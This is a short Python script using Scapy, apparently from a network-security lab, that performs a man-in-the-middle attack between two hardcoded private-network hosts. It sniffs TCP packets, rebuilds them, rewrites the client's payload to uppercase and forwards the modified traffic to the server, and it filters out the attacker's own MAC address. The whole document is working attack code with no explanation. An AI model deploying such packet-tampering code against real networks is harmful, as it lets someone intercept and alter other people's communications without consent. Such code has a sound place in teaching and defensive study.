#!/usr/bin/python3
from scapy.all import *
import re

USER_IP = '10.96.3.10'
USER_MAC = '42:b5:d7:b6:2a:07'
SERVER_IP = '10.96.3.20'
SERVER_MAC = '3a:34:e9:49:83:e9'

def spoof_pkt(pkt):

	if pkt[IP].src == USER_IP and pkt[IP].dst == SERVER_IP:

		newpkt = IP(bytes(pkt[IP]))
		del(newpkt.chksum)
		del(newpkt[TCP].payload)
		del(newpkt[TCP].chksum)

		if pkt[TCP].payload:
			data = pkt[TCP].payload.load
			newdata = data.upper();
			send(newpkt/newdata)
		else:
			send(newpkt)

	elif pkt[IP].src == SERVER_IP and pkt[IP].dst == USER_IP:
		newpkt = IP(bytes(pkt[IP]))
		del(newpkt.chksum)
		del(newpkt[TCP].chksum)
		send(newpkt)

pkt = sniff(iface='eth0', filter='tcp and not ether src e6:f0:bd:4a:fd:5d', prn=spoof_pkt)